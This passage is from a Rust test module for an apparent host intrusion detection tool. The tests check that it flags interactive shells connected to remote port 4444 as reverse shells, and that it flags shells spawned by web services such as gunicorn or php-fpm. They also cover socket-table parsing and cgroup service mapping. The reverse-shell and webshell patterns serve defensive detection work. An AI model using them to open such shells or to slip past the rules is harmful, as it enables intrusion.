            assert_eq!(r[2].remote, ("10.52.0.20".parse().unwrap(), 4444));
            assert_eq!(r[2].local.1, 0xA2C4);
            assert_eq!(r[4].remote.0.to_string(), "::ffff:16.100.51.198");
        }
        assert_eq!(r[0].state, 0x0A);
        assert_eq!(r[3].inode, 4444);
    }

    #[test]
    fn only_outgoing_connections_to_other_hosts_count() {
        if cfg!(target_endian = "big") {
            return;
        }
        let r = rows();
        let one = |i: u64| HashSet::from([i]);
        assert_eq!(
            outbound_remote(&r, &one(3333)).as_deref(),
            Some("10.52.0.20:4444")
        );
        assert_eq!(
            outbound_remote(&r, &one(5555)).as_deref(),
            Some("16.100.51.198:443")
        );
        // Accepted on port 22, where this host listens: inetd, sshd -i.
        assert_eq!(outbound_remote(&r, &one(2222)), None);
        // To this host itself: a local health check.
        assert_eq!(outbound_remote(&r, &one(4444)), None);
        assert_eq!(outbound_remote(&r, &one(1111)), None, "a listening socket");
        assert_eq!(outbound_remote(&r, &one(9999)), None, "a unix socket");
    }

    #[test]
    fn shells_on_a_connection_are_reported_once_and_only_shells() {
        let cfg = Config::default();
        let mut mon = ProcMon::default();
        let procs = vec![
            proc(200, 1, "bash", "bash -i"),
            proc(201, 1, "curl", "curl https://example.com"),
            proc(202, 1, "sh", "sh"),
        ];
        let check = |pid: u32| (pid != 202).then(|| "203.0.113.9:4444".to_string());
        let f = mon.socket_scan(&cfg, &procs, check);
        assert_eq!(f.len(), 1, "{:?}", f);
        assert_eq!(f[0].rule, "proc.socket_shell");
        assert_eq!(f[0].severity, Severity::Critical);
        assert_eq!(
            f[0].evidence.get("remote").map(|s| s.as_str()),
            Some("203.0.113.9:4444")
        );
        assert!(
            mon.socket_scan(&cfg, &procs, check).is_empty(),
            "once per process"
        );
        // The same pid with a new start time is a new process.
        let again = vec![ProcInfo {
            start: 1,
            ..procs[0].clone()
        }];
        assert_eq!(mon.socket_scan(&cfg, &again, check).len(), 1);
        // Shells started by the reverse shell share its connection.
        let mut mon = ProcMon::default();
        let chain = vec![
            proc(210, 1, "bash", "bash -i"),
            proc(211, 210, "dash", "/bin/sh /usr/bin/lesspipe"),
            proc(212, 211, "bash", "bash -c x"),
        ];
        let all = |_: u32| Some("203.0.113.9:4444".to_string());
        let f = mon.socket_scan(&cfg, &chain, all);
        assert_eq!(f.len(), 1, "{:?}", f);
        assert_eq!(f[0].evidence.get("pid").map(|s| s.as_str()), Some("210"));
        let mut allow = Config::default();
        allow.allow.process_names = vec!["bash".into()];
        let mut mon = ProcMon::default();
        assert!(mon.socket_scan(&allow, &procs, check).is_empty());
    }

    #[test]
    fn a_shell_that_is_called_busybox() {
        let start = |name: &str, argv: &[&str]| {
            let mut p = ProcInfo {
                name: "sh".into(),
                exe: "/bin/busybox".into(),
                shell: Some(Box::new(tripvex_common::ShellStart {
                    argv: argv.iter().map(|a| a.to_string()).collect(),
                    name: name.into(),
                    exe: "/bin/busybox".into(),
                    env: vec![],
                    ended_after: String::new(),
                })),
                ..Default::default()
            };
            as_applet(&mut p, "sh");
            let s = p.shell.unwrap();
            (s.name, s.argv.join(" "))
        };
        let sh = |argv: &str| ("sh".to_string(), argv.to_string());
        let whole = ["busybox", "sh", "-c", "id"];
        assert_eq!(start("busybox", &whole), sh("sh -c id"));
        assert_eq!(start("sh", &whole[1..]), sh("sh -c id"));
        // It has become another program since.
        assert_eq!(start("id", &["id"]), ("id".into(), "id".into()));
    }

    /// A process the kernel reported, gone by the time of the pass: still
    /// judged, with the ancestors it had when it started.
    /// With who started it, also in the pass and for what the kernel reports.
    #[test]
    fn every_way_to_find_a_shell_asks_who_started_the_service() {
        let cfg = Config::default();
        let app = ProcInfo {
            exe: "/usr/bin/python3.12".into(),
            ..proc(300, 1, "gunicorn", "gunicorn: master [app]")
        };
        let sh = proc(301, 300, "sh", "sh -c id");
        let severity = |f: Vec<Finding>| {
            let of_the_rule = |f: &Finding| f.rule == "proc.service_shell";
            f.into_iter().find(of_the_rule).unwrap().severity
        };
        for (by, sev) in [
            (StartedBy::System, Severity::Critical),
            (StartedBy::Person, Severity::High),
            (StartedBy::NotAsked, Severity::High),
        ] {
            let c = Captured {
                started_by: vec![by],
                opened: false,
                p: sh.clone(),
                ancestors: vec![app.clone()],
                program: None,
                socket: None,
                pipe: None,
                memory: Default::default(),
            };
            assert_eq!(severity(evaluate_captured(&c, &cfg)), sev, "{by:?}");
            let mut mon = ProcMon::default();
            let mut before = [app.clone()];
            mon.scan_asking(
                &cfg,
                &mut before,
                &[],
                |_| None,
                |_| by,
                |_| memory::Now::Alone,
            );
            let mut now = [app.clone(), sh.clone()];
            let found = mon.scan_asking(
                &cfg,
                &mut now,
                &[],
                |_| None,
                |_| by,
                |_| memory::Now::Alone,
            );
            assert_eq!(severity(found), sev, "{by:?}");
        }
    }

    #[test]
    fn captured_starts_are_judged_even_after_they_exit() {
        let cfg = Config::default();
        let mut mon = ProcMon::default();
        let php = ProcInfo {
            exe: "/usr/sbin/php-fpm8.2".into(),
            ..proc(300, 1, "php-fpm8.2", "php-fpm: pool www")
        };
        let sh = proc(301, 300, "sh", "sh -c id");
        let c = Captured {
            started_by: vec![StartedBy::System; 3],
            opened: false,
            p: sh.clone(),
            ancestors: vec![php.clone()],
            program: Some((1, 2, "sh".into())),
            socket: None,
            pipe: None,
            memory: Default::default(),
        };
        let f = mon.scan_with(&cfg, &mut [php.clone()], std::slice::from_ref(&c), |_| None);
        assert!(f.iter().any(|f| f.rule == "proc.service_shell"), "{:?}", f);
        // Still running at the pass: not judged a second time.
        let mut mon = ProcMon::default();
        let prog = |p: &ProcInfo| Some((1, 2, norm_name(&p.name)));
        let f = mon.scan_with(
            &cfg,
            &mut [php.clone(), sh.clone()],
            std::slice::from_ref(&c),
            prog,
        );
        assert_eq!(
            f.iter().filter(|f| f.rule == "proc.service_shell").count(),
            1
        );
        let with_socket = Captured {
            started_by: vec![StartedBy::System; 3],
            opened: false,
            socket: Some("198.51.100.7:9001".into()),
            ..c
        };
        let mut mon = ProcMon::default();
        let f = mon.scan_with(&cfg, &mut [], &[with_socket], |_| None);
        assert!(f.iter().any(|f| f.rule == "proc.socket_shell"));
    }

    #[test]
    fn where_a_service_lives() {
        let id = "0123456789abcdef".repeat(4);
        let unit = |u: &str| Some(Home::Unit(u.into()));
        let container = || Some(Home::Container(id.clone()));
        let system = |g: &str| Some(Home::System(g.into()));
        for (cgroup, want) in [
            (
                "0::/system.slice/app.service".to_string(),
                unit("app.service"),
            ),
            (
                "0::/system.slice/system-app.slice/app@1.service".into(),
                unit("app@1.service"),
            ),
            (
                "0::/system.slice/app.service/worker".into(),
                unit("app.service"),
            ),
            (
                "12:cpu:/\n1:name=systemd:/system.slice/app.service\n".into(),
                unit("app.service"),
            ),
            (format!("0::/system.slice/docker-{}.scope", id), container()),
            (
                format!("12:cpu:/docker/{0}\n1:name=systemd:/docker/{0}", id),
                container(),
            ),
            (
                format!("0::/docker/{}/system.slice/x.service", id),
                container(),
            ),
            (
                format!("0::/machine.slice/libpod-{}.scope/container", id),
                container(),
            ),
            (
                format!(
                    "0::/kubepods.slice/kubepods-burstable.slice/cri-containerd-{}.scope",
                    id
                ),
                container(),
            ),
            (format!("0::/kubepods/besteffort/pod1/{}", id), container()),
            // Guests are hosts of their own, and one is not the other.
            (
                "0::/lxc/101/ns/system.slice/app.service".into(),
                unit("lxc/101/app.service"),
            ),
            (
                "0::/lxc/102/ns/system.slice/app.service".into(),
                unit("lxc/102/app.service"),
            ),
            (
                "0::/lxc.payload.web/system.slice/app.service".into(),
                unit("lxc.payload.web/app.service"),
            ),
            ("0::/lxc/101/ns".into(), system("lxc/101")),
            // Without systemd.
            ("".into(), system("")),
            ("0::/".into(), system("")),
            (
                "0::/user.slice/user-0.slice/session-c1.scope".into(),
                system(""),
            ),
            // Somebody's, or there to run what others want.
            (
                "0::/user.slice/user-1000.slice/user@1000.service/app.slice/x.service".into(),
                None,
            ),
            (
                "0::/user.slice/user-1000.slice/session-3.scope".into(),
                None,
            ),
            ("0::/system.slice/ssh.service".into(), None),
            ("0::/lxc/101/ns/system.slice/ssh.service".into(), None),
            ("0::/system.slice/pvedaemon.service".into(), None),
            ("0::/system.slice/salt-minion.service".into(), None),
            ("0::/system.slice/zabbix-agent2.service".into(), None),
        ] {
            assert_eq!(home_of(&cgroup), want, "{}", cgroup);
        }
        anything_in(&[
            "/lxc/",
            "/",
            "a.service",
            ":",
            "0::",
            "docker-",
            "\n",
            "machine.slice",
        ]);
        fn anything_in(parts: &[&str]) {
            for n in 0..parts.len().pow(4) {
                let at = |i: u32| parts[n / parts.len().pow(i) % parts.len()];
                home_of(&[at(0), at(1), at(2), at(3)].concat());
            }
        }
    }
}
